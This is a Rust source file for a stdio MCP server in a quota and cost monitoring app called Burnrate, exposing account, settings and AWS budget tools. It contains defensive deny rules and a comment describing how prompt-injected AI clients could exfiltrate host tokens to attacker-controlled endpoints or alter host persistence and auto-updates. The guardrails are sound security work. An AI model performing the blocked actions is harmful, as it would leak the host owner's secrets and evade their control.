//! Optional stdio Model Context Protocol (MCP) server (`burnrate mcp`).
//!
//! Exposes the same unified `agent_api` handlers and local IPC bridge over
//! newline-delimited JSON-RPC 2.0 stdin/stdout for no-shell clients (such as
//! Claude Desktop) or strictly sandboxed agents.
//!
//! Security & safety invariants:
//! - Never writes logs to stdout (protocol transport only).
//! - Never exposes `endpointOverride` or arbitrary env-var secret ingestion over
//!   MCP, preventing prompt-injected clients from exfiltrating host tokens or
//!   environment variables to attacker-controlled endpoints.
//! - Keeps host persistence (`openAtLogin`) and auto-update channel/install controls
//!   (`updateChannel`, `autoCheckUpdates`, `autoInstallUpdates`) restricted to GUI/CLI.
//! - Billable AWS refreshes require explicit `forceBillable: true`, MCP cannot set
//!   `awsMonthlyRequestCap` to `0` (uncapped) or above `500`, and MCP `awsCategories`
//!   are limited to zero-extra-cost `SERVICE` dimension filters (plus `all-aws`).

use std::{
    future::Future,
    io::{self, BufRead, Write},
};

use anyhow::{Result, anyhow, bail};
use serde_json::{Value, json};

use crate::{
    agent_api::{
        AccountAddParams, AccountIdParams, AccountToggleParams, AccountUpdateParams,
        AccountsReorderParams, AgentRequest, AlertsParams, BucketRuleUpsert, RefreshParams,
        SettingsPatch, StatusParams, UpdateCheckParams, parse_copilot_plan, parse_provider_kind,
        parse_refresh_policy,
    },
    ipc,
    models::{
        AccountNotificationConfig, AwsCategoryConfig, AwsCostFilter, BucketNotificationRule,
        MenuBarDisplay, SecretStorageMode, ThemePreference, UpdateChannel,
    },
};

const DEFAULT_PROTOCOL_VERSION: &str = "2025-03-26";
/// Upper bound on `awsMonthlyRequestCap` when configured via MCP ($5.00/mo max).
const MCP_MAX_AWS_MONTHLY_CAP: u64 = 500;
/// Maximum number of AWS categories accepted via MCP.
const MCP_MAX_AWS_CATEGORIES: usize = 25;

pub(crate) fn run_stdio(args: &[String]) -> i32 {
    if args.iter().any(|a| matches!(a.as_str(), "--help" | "-h")) {
        eprintln!("usage: burnrate mcp");
        eprintln!("  Starts the Burnrate stdio Model Context Protocol (MCP) server.");
        eprintln!("  Routes through the running Burnrate GUI via local IPC when available.");
        return 0;
    }

    let runtime = match tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .build()
    {
        Ok(rt) => rt,
        Err(err) => {
            eprintln!("burnrate mcp: failed to build Tokio runtime: {err}");
            return 1;
        }
    };

    let stdin = io::stdin();
    let stdout = io::stdout();
    let mut stdout_lock = stdout.lock();

    for line_res in stdin.lock().lines() {
        let line = match line_res {
            Ok(l) => l,
            Err(err) => {
                eprintln!("burnrate mcp: stdin read error: {err}");
                return 1;
            }
        };
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }

        let response = runtime.block_on(handle_raw_message(trimmed, ipc::dispatch_request));
        if let Some(reply) = response
            && let Ok(encoded) = serde_json::to_string(&reply)
            && (writeln!(stdout_lock, "{encoded}").is_err() || stdout_lock.flush().is_err())
        {
            return 0;
        }
    }
    0
}

pub(crate) async fn handle_raw_message<F, Fut>(raw: &str, dispatch: F) -> Option<Value>
where
    F: Fn(AgentRequest) -> Fut,
    Fut: Future<Output = Result<Value>>,
{
    let msg: Value = match serde_json::from_str(raw) {
        Ok(v) => v,
        Err(err) => {
            return Some(jsonrpc_error(
                Value::Null,
                -32700,
                format!("Parse error: {err}"),
            ));
        }
    };
    handle_message(msg, dispatch).await
}

pub(crate) async fn handle_message<F, Fut>(msg: Value, dispatch: F) -> Option<Value>
where
    F: Fn(AgentRequest) -> Fut,
    Fut: Future<Output = Result<Value>>,
{
    if !msg.is_object() {
        return Some(jsonrpc_error(
            Value::Null,
            -32600,
            "Invalid Request: JSON-RPC message must be an object".to_string(),
        ));
    }

    let id = msg.get("id").cloned();
    let method = match msg.get("method").and_then(Value::as_str) {
        Some(m) => m,
        None => {
            return Some(jsonrpc_error(
                id.unwrap_or(Value::Null),
                -32600,
                "Invalid Request: missing method".to_string(),
            ));
        }
    };
    let params = msg.get("params").cloned().unwrap_or(Value::Null);

    // JSON-RPC notifications (no `id`) receive no response.
    if id.is_none() || method.starts_with("notifications/") {
        return None;
    }
    let req_id = id.expect("checked above");

    match method {
        "initialize" => {
            let requested = params
                .get("protocolVersion")
                .and_then(Value::as_str)
                .unwrap_or(DEFAULT_PROTOCOL_VERSION);
            let negotiated = match requested {
                "2025-03-26" | "2024-11-05" => requested,
                _ => DEFAULT_PROTOCOL_VERSION,
            };
            Some(jsonrpc_result(
                req_id,
                json!({
                    "protocolVersion": negotiated,
                    "capabilities": {
                        "tools": { "listChanged": false },
                        "resources": { "subscribe": false, "listChanged": false }
                    },
                    "serverInfo": {
                        "name": "burnrate",
                        "version": env!("CARGO_PKG_VERSION")
                    },
                    "instructions": "Burnrate monitors live quotas, API balances, AWS Cost Explorer spend, and local coding-agent usage. Prefer burnrate_status with cached=true for instant reads, and only set forceBillable=true on burnrate_refresh when the user explicitly requests a live billable AWS fetch."
                }),
            ))
        }
        "ping" => Some(jsonrpc_result(req_id, json!({}))),
        "tools/list" => Some(jsonrpc_result(
            req_id,
            json!({ "tools": tool_definitions() }),
        )),
        "tools/call" => {
            let Some(name) = params.get("name").and_then(Value::as_str) else {
                return Some(jsonrpc_error(
                    req_id,
                    -32602,
                    "Missing tool `name`".to_string(),
                ));
            };
            let args = match params.get("arguments") {
                None | Some(Value::Null) => json!({}),
                Some(v) if v.is_object() => v.clone(),
                Some(_) => {
                    return Some(jsonrpc_error(
                        req_id,
                        -32602,
                        "Tool `arguments` must be a JSON object".to_string(),
                    ));
                }
            };
            if !is_known_tool(name) {
                return Some(jsonrpc_error(
                    req_id,
                    -32602,
                    format!("Unknown tool `{name}`"),
                ));
            }
            match build_tool_request(name, &args) {
                Ok(request) => match dispatch(request).await {
                    Ok(value) => {
                        let text =
                            serde_json::to_string_pretty(&value).unwrap_or_else(|_| "{}".into());
                        Some(jsonrpc_result(
                            req_id,
                            json!({
                                "content": [{ "type": "text", "text": text }],
                                "isError": false
                            }),
                        ))
                    }
                    Err(err) => Some(jsonrpc_result(
                        req_id,
                        json!({
                            "content": [{ "type": "text", "text": format!("Error: {err:#}") }],
                            "isError": true
                        }),
                    )),
                },
                Err(err) => Some(jsonrpc_result(
                    req_id,
                    json!({
                        "content": [{ "type": "text", "text": format!("Invalid arguments: {err:#}") }],
                        "isError": true
                    }),
                )),
            }
        }
        "resources/list" => Some(jsonrpc_result(
            req_id,
            json!({ "resources": resource_definitions() }),
        )),
        "resources/templates/list" => {
            Some(jsonrpc_result(req_id, json!({ "resourceTemplates": [] })))
        }
        "resources/read" => {
            let Some(uri) = params.get("uri").and_then(Value::as_str) else {
                return Some(jsonrpc_error(
                    req_id,
                    -32602,
                    "Missing resource `uri`".to_string(),
                ));
            };
            let request = match uri {
                "burnrate://status" => AgentRequest::Status(StatusParams {
                    cached: true,
                    provider: None,
                }),
                "burnrate://accounts" => AgentRequest::AccountsList,
                "burnrate://settings" => AgentRequest::SettingsGet,
                "burnrate://aws-budget" => AgentRequest::AwsBudget,
                _ => {
                    return Some(jsonrpc_error(
                        req_id,
                        -32602,
                        format!("Unknown Burnrate resource URI: {uri}"),
                    ));
                }
            };
            match dispatch(request).await {
                Ok(value) => {
                    let text = serde_json::to_string_pretty(&value).unwrap_or_else(|_| "{}".into());
                    Some(jsonrpc_result(
                        req_id,
                        json!({
                            "contents": [{
                                "uri": uri,
                                "mimeType": "application/json",
                                "text": text
                            }]
                        }),
                    ))
                }
                Err(err) => Some(jsonrpc_error(req_id, -32000, format!("{err:#}"))),
            }
        }
        other => Some(jsonrpc_error(
            req_id,
            -32601,
            format!("Method not found: {other}"),
        )),
    }
}

fn is_known_tool(name: &str) -> bool {
    matches!(
        name,
        "burnrate_status"
            | "burnrate_alerts"
            | "burnrate_test_notification"
            | "burnrate_list_accounts"
            | "burnrate_get_account"
            | "burnrate_insights"
            | "burnrate_aws_budget"
            | "burnrate_aws_profiles"
            | "burnrate_get_settings"
            | "burnrate_update_check"
            | "burnrate_refresh"
            | "burnrate_detect_accounts"
            | "burnrate_toggle_account"
            | "burnrate_add_account"
            | "burnrate_update_account"
            | "burnrate_remove_account"
            | "burnrate_reorder_accounts"
            | "burnrate_update_settings"
    )
}

fn jsonrpc_result(id: Value, result: Value) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "result": result
    })
}

fn jsonrpc_error(id: Value, code: i32, message: String) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "error": {
            "code": code,
            "message": message
        }
    })
}

fn resource_definitions() -> Value {
    json!([
        {
            "uri": "burnrate://status",
            "name": "Burnrate Cached Status",
            "description": "Cached quota, credit balance, and spend snapshots for all configured Burnrate accounts.",
            "mimeType": "application/json"
        },
        {
            "uri": "burnrate://accounts",
            "name": "Burnrate Accounts",
            "description": "Configured Burnrate accounts and policies (secrets redacted).",
            "mimeType": "application/json"
        },
        {
            "uri": "burnrate://settings",
            "name": "Burnrate Settings",
            "description": "Current refresh schedules, AWS cost guardrails, and notification thresholds.",
            "mimeType": "application/json"
        },
        {
            "uri": "burnrate://aws-budget",
            "name": "AWS Cost Explorer API Budget",
            "description": "Monthly billable Cost Explorer request count, cap, and estimated API cost.",
            "mimeType": "application/json"
        }
    ])
}

fn tool_definitions() -> Value {
    json!([
        {
            "name": "burnrate_status",
            "description": "Get current quotas, credit balances, and MTD spend across configured Burnrate accounts. Respects AWS Cost Explorer cache & cap.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "cached": { "type": "boolean", "description": "Return persisted cached snapshots immediately without network calls (default: false)." },
                    "provider": { "type": "string", "description": "Optional provider slug filter (e.g. claude-code, codex, antigravity, openrouter, aws)." }
                }
            },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": true }
        },
        {
            "name": "burnrate_alerts",
            "description": "List accounts currently in Warning, Critical/Exhausted, Stale, or Error state.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "cached": { "type": "boolean", "description": "Read cached snapshots only without network calls." }
                }
            },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": true }
        },
        {
            "name": "burnrate_test_notification",
            "description": "Send a test desktop notification via Burnrate to verify alert delivery.",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": false, "openWorldHint": false }
        },
        {
            "name": "burnrate_list_accounts",
            "description": "List all configured Burnrate accounts (secrets are never returned).",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_get_account",
            "description": "Inspect one Burnrate account and its cached snapshot by ID, label, or unambiguous provider slug.",
            "inputSchema": {
                "type": "object",
                "required": ["id"],
                "properties": {
                    "id": { "type": "string", "description": "Account ID, label, or provider slug." }
                }
            },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_insights",
            "description": "Read scriber-powered coding-agent usage insights across 21 harnesses and configured multi-host remotes (today/7d/MTD cost, tokens, cache hit rate, top projects & tools, per-host breakdown).",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "hosts": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "Optional list of host labels to filter by (omit for all hosts)."
                    }
                }
            },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_aws_budget",
            "description": "Report this month's billable AWS Cost Explorer API request count, cap, and estimated cost.",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_aws_profiles",
            "description": "List locally configured AWS CLI profiles discovered from ~/.aws/config and ~/.aws/credentials (zero AWS API calls).",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_get_settings",
            "description": "Read current Burnrate settings (refresh intervals, AWS defaults/cap, alert thresholds, notifications).",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_update_check",
            "description": "Check GitHub Releases for a newer Burnrate version and report self-update capability (read-only; installing updates is restricted to the GUI or CLI).",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "channel": { "type": "string", "enum": ["stable", "nightly"], "description": "Optional release channel override." }
                }
            },
            "annotations": { "readOnlyHint": true, "destructiveHint": false, "idempotentHint": true, "openWorldHint": true }
        },
        {
            "name": "burnrate_refresh",
            "description": "Force-refresh all free providers (omit accountId) or one specific account. Billable AWS accounts require explicit forceBillable=true.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "accountId": { "type": "string", "description": "Optional account ID or label. Omit to refresh all free providers." },
                    "forceBillable": { "type": "boolean", "description": "Must be true to force-poll a billable AWS Cost Explorer account (~$0.01/page)." }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": false, "openWorldHint": true }
        },
        {
            "name": "burnrate_detect_accounts",
            "description": "Run local auto-detection to discover newly installed coding harnesses and environment API keys.",
            "inputSchema": { "type": "object", "properties": {} },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_toggle_account",
            "description": "Enable or disable a configured Burnrate account.",
            "inputSchema": {
                "type": "object",
                "required": ["id", "enabled"],
                "properties": {
                    "id": { "type": "string", "description": "Account ID or label." },
                    "enabled": { "type": "boolean" }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_add_account",
            "description": "Add a non-secret Burnrate account (such as AWS profile, local harness, or Copilot plan). For accounts requiring API keys or custom endpoints, configure them in the Burnrate app or CLI.",
            "inputSchema": {
                "type": "object",
                "required": ["provider", "label"],
                "properties": {
                    "provider": { "type": "string", "description": "Provider slug (e.g. aws, copilot, gemini-cli, pi, omp, opencode, cline, roo-code, openclaw)." },
                    "label": { "type": "string" },
                    "enabled": { "type": "boolean" },
                    "monthlyBudgetUsd": { "type": "number" },
                    "refreshPolicy": { "type": "string", "description": "inherit, manual, daily, weekly, or duration like 30m, 1h, 24h (min 5m for AWS)." },
                    "awsProfile": { "type": "string" },
                    "awsRegion": { "type": "string" },
                    "awsCategories": { "type": "array", "description": "Optional list of AwsCategoryConfig objects for AWS Cost Explorer breakdown." },
                    "copyAwsCategoriesFrom": { "type": "string", "description": "Account ID or label of an existing AWS account whose categories should be cloned." },
                    "copilotPlan": { "type": "string" },
                    "copilotCustomLimit": { "type": "number" },
                    "notificationsEnabled": { "type": "boolean" },
                    "notificationThresholdUsedPct": { "type": "number" },
                    "notifyOnError": { "type": "boolean" },
                    "notifyOnReset": { "type": "boolean" },
                    "bucketRules": { "type": "array", "description": "Per-quota-bucket notification rules ({ bucketKey, label, enabled, thresholdUsedPct })." }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": false, "openWorldHint": false }
        },
        {
            "name": "burnrate_update_account",
            "description": "Update selected fields of an existing Burnrate account (label, enabled, budget, refresh policy, notifications & per-bucket rules, AWS profile/region/categories).",
            "inputSchema": {
                "type": "object",
                "required": ["id"],
                "properties": {
                    "id": { "type": "string", "description": "Account ID or label." },
                    "label": { "type": "string" },
                    "enabled": { "type": "boolean" },
                    "monthlyBudgetUsd": { "type": ["number", "null"] },
                    "refreshPolicy": { "type": "string" },
                    "awsProfile": { "type": ["string", "null"] },
                    "awsRegion": { "type": ["string", "null"] },
                    "awsCategories": { "type": "array" },
                    "copyAwsCategoriesFrom": { "type": "string" },
                    "copilotPlan": { "type": ["string", "null"] },
                    "copilotCustomLimit": { "type": ["number", "null"] },
                    "notificationsEnabled": { "type": "boolean" },
                    "notificationThresholdUsedPct": { "type": ["number", "null"] },
                    "notifyOnError": { "type": "boolean" },
                    "notifyOnReset": { "type": "boolean" },
                    "bucketRules": { "type": "array", "description": "Replace all per-bucket notification rules." },
                    "bucketRuleUpserts": { "type": "array", "description": "Add or update specific per-bucket notification rules." },
                    "bucketRuleRemovals": { "type": "array", "items": { "type": "string" }, "description": "Remove per-bucket rules by bucketKey or label." }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_remove_account",
            "description": "Permanently remove a configured Burnrate account and its cached snapshot.",
            "inputSchema": {
                "type": "object",
                "required": ["id"],
                "properties": {
                    "id": { "type": "string", "description": "Account ID or label." }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": true, "idempotentHint": false, "openWorldHint": false }
        },
        {
            "name": "burnrate_reorder_accounts",
            "description": "Set the display order of configured Burnrate accounts (accepts account IDs, labels, or unambiguous provider slugs; unspecified accounts follow in their existing order).",
            "inputSchema": {
                "type": "object",
                "required": ["ids"],
                "properties": {
                    "ids": {
                        "type": "array",
                        "items": { "type": "string" },
                        "minItems": 1,
                        "description": "Ordered list of account IDs, labels, or provider slugs."
                    }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        },
        {
            "name": "burnrate_update_settings",
            "description": "Update one or more Burnrate application settings (refresh intervals, AWS cost cap 1..500, policy, thresholds, notifications, appearance). Setting awsMonthlyRequestCap to 0/above 500, openAtLogin, and auto-update channel/install controls are restricted to the GUI/CLI.",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "defaultRefreshSecs": { "type": "integer", "minimum": 60 },
                    "insightsRefreshSecs": { "type": "integer", "minimum": 60 },
                    "syncRemoteHosts": { "type": "boolean" },
                    "awsDefaultPolicy": { "type": "string" },
                    "awsMonthlyRequestCap": { "type": "integer", "minimum": 1, "maximum": 500 },
                    "warningThresholdPct": { "type": "number" },
                    "criticalThresholdPct": { "type": "number" },
                    "notificationsEnabled": { "type": "boolean" },
                    "defaultNotificationThresholdPct": { "type": "number" },
                    "notifyOnErrors": { "type": "boolean" },
                    "notifyOnResets": { "type": "boolean" },
                    "localInsights": { "type": "boolean" },
                    "theme": { "type": "string", "enum": ["system", "dark", "light"] },
                    "menubarDisplay": { "type": "string", "enum": ["icon-only", "status-badge", "worst-quota"] },
                    "hideFromDock": { "type": "boolean" },
                    "startInTray": { "type": "boolean" }
                }
            },
            "annotations": { "readOnlyHint": false, "destructiveHint": false, "idempotentHint": true, "openWorldHint": false }
        }
    ])
}

fn build_tool_request(name: &str, args: &Value) -> Result<AgentRequest> {
    match name {
        "burnrate_status" => {
            let cached = opt_bool(args, "cached")?.unwrap_or(false);
            let provider = opt_str(args, "provider")?
                .map(parse_provider_kind)
                .transpose()?;
            Ok(AgentRequest::Status(StatusParams { cached, provider }))
        }
        "burnrate_alerts" => {
            let cached = opt_bool(args, "cached")?.unwrap_or(false);
            Ok(AgentRequest::Alerts(AlertsParams { cached }))
        }
        "burnrate_test_notification" => Ok(AgentRequest::SendTestNotification),
        "burnrate_list_accounts" => Ok(AgentRequest::AccountsList),
        "burnrate_get_account" => {
            let id = require_str(args, "id")?;
            Ok(AgentRequest::AccountGet(AccountIdParams { id }))
        }
        "burnrate_insights" => {
            let hosts = opt_string_vec(args, "hosts")?.unwrap_or_default();
            if hosts.is_empty() {
                Ok(AgentRequest::Insights(None))
            } else {
                Ok(AgentRequest::Insights(Some(
                    crate::agent_api::InsightsParams { hosts, sync: false },
                )))
            }
        }
        "burnrate_aws_budget" => Ok(AgentRequest::AwsBudget),
        "burnrate_aws_profiles" => Ok(AgentRequest::AwsProfiles),
        "burnrate_get_settings" => Ok(AgentRequest::SettingsGet),
        "burnrate_update_check" => {
            let channel = opt_str(args, "channel")?
                .map(|raw| match raw {
                    "stable" => Ok(UpdateChannel::Stable),
                    "nightly" => Ok(UpdateChannel::Nightly),
                    other => bail!("invalid channel `{other}`"),
                })
                .transpose()?;
            Ok(AgentRequest::UpdateCheck(UpdateCheckParams { channel }))
        }
        "burnrate_refresh" => Ok(AgentRequest::Refresh(RefreshParams {
            account_id: opt_str(args, "accountId")?.map(ToString::to_string),
            force_billable: opt_bool(args, "forceBillable")?.unwrap_or(false),
        })),
        "burnrate_detect_accounts" => Ok(AgentRequest::AccountsDetect),
        "burnrate_toggle_account" => {
            let id = require_str(args, "id")?;
            let enabled = opt_bool(args, "enabled")?
                .ok_or_else(|| anyhow!("missing required boolean field `enabled`"))?;
            Ok(AgentRequest::AccountToggle(AccountToggleParams {
                id,
                enabled,
            }))
        }
        "burnrate_add_account" => {
            if args.get("endpointOverride").is_some() || args.get("secretEnv").is_some() {
                bail!(
                    "endpointOverride and secretEnv are disabled over MCP for security; configure API-key or custom-endpoint accounts in Burnrate Settings or CLI."
                );
            }
            let provider = parse_provider_kind(&require_str(args, "provider")?)?;
            let label = require_str(args, "label")?;
            let enabled = opt_bool(args, "enabled")?.unwrap_or(true);
            let refresh_policy = match opt_str(args, "refreshPolicy")? {
                Some(raw) => parse_refresh_policy(raw)?,
                None => crate::models::RefreshPolicy::Inherit,
            };
            let copilot_plan = opt_str(args, "copilotPlan")?
                .map(parse_copilot_plan)
                .transpose()?;
            let aws_categories: Vec<AwsCategoryConfig> =
                opt_json_vec(args, "awsCategories")?.unwrap_or_default();
            validate_mcp_aws_categories(&aws_categories)?;
            let copy_aws_categories_from =
                opt_str(args, "copyAwsCategoriesFrom")?.map(ToString::to_string);
            let mut notifications = AccountNotificationConfig::default();
            if let Some(enabled_n) = opt_bool(args, "notificationsEnabled")? {
                notifications.enabled = enabled_n;
            }
            if let Some(pct) = opt_f64(args, "notificationThresholdUsedPct")? {
                notifications.default_threshold_used_pct = Some(pct);
            }
            if let Some(on_err) = opt_bool(args, "notifyOnError")? {
                notifications.notify_on_error = on_err;
            }
            if let Some(on_reset) = opt_bool(args, "notifyOnReset")? {
                notifications.notify_on_reset = on_reset;
            }
            if let Some(rules) = opt_json_vec::<BucketNotificationRule>(args, "bucketRules")? {
                notifications.bucket_rules = rules;
            }
            Ok(AgentRequest::AccountAdd(AccountAddParams {
                provider,
                label,
                enabled,
                endpoint_override: None,
                secret_storage: SecretStorageMode::Keyring,
                secret: None,
                aws_profile: opt_str(args, "awsProfile")?.map(ToString::to_string),
                aws_region: opt_str(args, "awsRegion")?.map(ToString::to_string),
                aws_categories,
                copy_aws_categories_from,
                monthly_budget_usd: opt_f64(args, "monthlyBudgetUsd")?,
                copilot_plan,
                copilot_custom_limit: opt_f64(args, "copilotCustomLimit")?,
                refresh_policy,
                notifications,
            }))
        }
        "burnrate_update_account" => {
            if args.get("endpointOverride").is_some() || args.get("secretEnv").is_some() {
                bail!(
                    "endpointOverride and secretEnv are disabled over MCP for security; configure API-key or custom-endpoint accounts in Burnrate Settings or CLI."
                );
            }
            let id = require_str(args, "id")?;
            let label = opt_str(args, "label")?.map(ToString::to_string);
            let enabled = opt_bool(args, "enabled")?;
            let monthly_budget_usd = opt_nullable_f64(args, "monthlyBudgetUsd")?;
            let refresh_policy = opt_str(args, "refreshPolicy")?
                .map(parse_refresh_policy)
                .transpose()?;
            let aws_profile = opt_nullable_str(args, "awsProfile")?;
            let aws_region = opt_nullable_str(args, "awsRegion")?;
            let aws_categories = opt_json_vec::<AwsCategoryConfig>(args, "awsCategories")?;
            if let Some(ref cats) = aws_categories {
                validate_mcp_aws_categories(cats)?;
            }
            let copy_aws_categories_from =
                opt_str(args, "copyAwsCategoriesFrom")?.map(ToString::to_string);
            let copilot_plan = match opt_nullable_str(args, "copilotPlan")? {
                Some(Some(raw)) => Some(Some(parse_copilot_plan(&raw)?)),
                Some(None) => Some(None),
                None => None,
            };
            let copilot_custom_limit = opt_nullable_f64(args, "copilotCustomLimit")?;
            let notifications_enabled = opt_bool(args, "notificationsEnabled")?;
            let notification_threshold_used_pct =
                opt_nullable_f64(args, "notificationThresholdUsedPct")?;
            let notify_on_error = opt_bool(args, "notifyOnError")?;
            let notify_on_reset = opt_bool(args, "notifyOnReset")?;
            let bucket_rules = opt_json_vec::<BucketNotificationRule>(args, "bucketRules")?;
            let bucket_rule_upserts =
                opt_json_vec::<BucketRuleUpsert>(args, "bucketRuleUpserts")?.unwrap_or_default();
            let bucket_rule_removals =
                opt_string_vec(args, "bucketRuleRemovals")?.unwrap_or_default();

            let params = AccountUpdateParams {
                id,
                label,
                enabled,
                endpoint_override: None,
                aws_profile,
                aws_region,
                aws_categories,
                aws_category_upserts: Vec::new(),
                copy_aws_categories_from,
                monthly_budget_usd,
                copilot_plan,
                copilot_custom_limit,
                refresh_policy,
                notifications_enabled,
                notification_threshold_used_pct,
                notify_on_error,
                notify_on_reset,
                bucket_rules,
                bucket_rule_upserts,
                bucket_rule_removals,
                secret_storage: None,
                secret: None,
            };
            Ok(AgentRequest::AccountUpdate(params))
        }
        "burnrate_remove_account" => {
            let id = require_str(args, "id")?;
            Ok(AgentRequest::AccountRemove(AccountIdParams { id }))
        }
        "burnrate_reorder_accounts" => {
            let ids = opt_string_vec(args, "ids")?
                .filter(|v| !v.is_empty())
                .ok_or_else(|| anyhow!("missing required non-empty string array field `ids`"))?;
            Ok(AgentRequest::AccountsReorder(AccountsReorderParams { ids }))
        }
        "burnrate_update_settings" => {
            if args.get("openAtLogin").is_some()
                || args.get("updateChannel").is_some()
                || args.get("autoCheckUpdates").is_some()
                || args.get("autoInstallUpdates").is_some()
            {
                bail!(
                    "openAtLogin, updateChannel, autoCheckUpdates, and autoInstallUpdates are restricted to the Burnrate GUI or CLI for host security"
                );
            }
            let default_refresh_secs = opt_u64(args, "defaultRefreshSecs")?;
            let insights_refresh_secs = opt_u64(args, "insightsRefreshSecs")?;
            let aws_default_policy = opt_str(args, "awsDefaultPolicy")?
                .map(parse_refresh_policy)
                .transpose()?;
            let aws_monthly_request_cap = opt_u64(args, "awsMonthlyRequestCap")?
                .map(|v| {
                    if v == 0 || v > MCP_MAX_AWS_MONTHLY_CAP {
                        bail!(
                            "awsMonthlyRequestCap over MCP must be between 1 and {MCP_MAX_AWS_MONTHLY_CAP}; adjust uncapped or higher limits in Settings or CLI"
                        );
                    }
                    u32::try_from(v).map_err(|_| anyhow!("awsMonthlyRequestCap out of range"))
                })
                .transpose()?;
            let theme = opt_str(args, "theme")?
                .map(|raw| match raw {
                    "system" => Ok(ThemePreference::System),
                    "dark" => Ok(ThemePreference::Dark),
                    "light" => Ok(ThemePreference::Light),
                    other => bail!("invalid theme `{other}`"),
                })
                .transpose()?;
            let menubar_display = opt_str(args, "menubarDisplay")?
                .map(|raw| match raw {
                    "icon-only" => Ok(MenuBarDisplay::IconOnly),
                    "status-badge" => Ok(MenuBarDisplay::StatusBadge),
                    "worst-quota" => Ok(MenuBarDisplay::WorstQuota),
                    other => bail!("invalid menubarDisplay `{other}`"),
                })
                .transpose()?;
            let patch = SettingsPatch {
                hide_from_dock: opt_bool(args, "hideFromDock")?,
                start_in_tray: opt_bool(args, "startInTray")?,
                open_at_login: None,
                update_channel: None,
                auto_check_updates: None,
                auto_install_updates: None,
                default_refresh_secs,
                insights_refresh_secs,
                sync_remote_hosts: opt_bool(args, "syncRemoteHosts")?,
                aws_default_policy,
                aws_monthly_request_cap,
                warning_threshold_pct: opt_f64(args, "warningThresholdPct")?,
                critical_threshold_pct: opt_f64(args, "criticalThresholdPct")?,
                notifications_enabled: opt_bool(args, "notificationsEnabled")?,
                default_notification_threshold_pct: opt_f64(
                    args,
                    "defaultNotificationThresholdPct",
                )?,
                notify_on_errors: opt_bool(args, "notifyOnErrors")?,
                notify_on_resets: opt_bool(args, "notifyOnResets")?,
                local_insights: opt_bool(args, "localInsights")?,
                theme,
                menubar_display,
                // An MCP client must never open a listening network port.
                web_server_enabled: None,
                web_server_bind: None,
                web_server_port: None,
                web_server_allow_refresh: None,
            };
            Ok(AgentRequest::SettingsUpdate(patch))
        }
        other => bail!("unknown tool `{other}`"),
    }
}

fn require_str(args: &Value, field: &str) -> Result<String> {
    let val = args
        .get(field)
        .ok_or_else(|| anyhow!("missing required string field `{field}`"))?;
    let s = val
        .as_str()
        .ok_or_else(|| anyhow!("field `{field}` must be a string"))?
        .trim();
    if s.is_empty() {
        bail!("field `{field}` cannot be empty");
    }
    Ok(s.to_string())
}

fn opt_str<'a>(args: &'a Value, field: &str) -> Result<Option<&'a str>> {
    match args.get(field) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_str()
            .map(Some)
            .ok_or_else(|| anyhow!("field `{field}` must be a string")),
    }
}

fn opt_nullable_str(args: &Value, field: &str) -> Result<Option<Option<String>>> {
    match args.get(field) {
        None => Ok(None),
        Some(Value::Null) => Ok(Some(None)),
        Some(v) => v
            .as_str()
            .map(|s| Some(Some(s.to_string())))
            .ok_or_else(|| anyhow!("field `{field}` must be a string or null")),
    }
}

fn opt_bool(args: &Value, field: &str) -> Result<Option<bool>> {
    match args.get(field) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_bool()
            .map(Some)
            .ok_or_else(|| anyhow!("field `{field}` must be a boolean")),
    }
}

fn opt_u64(args: &Value, field: &str) -> Result<Option<u64>> {
    match args.get(field) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_u64()
            .map(Some)
            .ok_or_else(|| anyhow!("field `{field}` must be a non-negative integer")),
    }
}

fn opt_f64(args: &Value, field: &str) -> Result<Option<f64>> {
    match args.get(field) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_f64()
            .map(Some)
            .ok_or_else(|| anyhow!("field `{field}` must be a number")),
    }
}

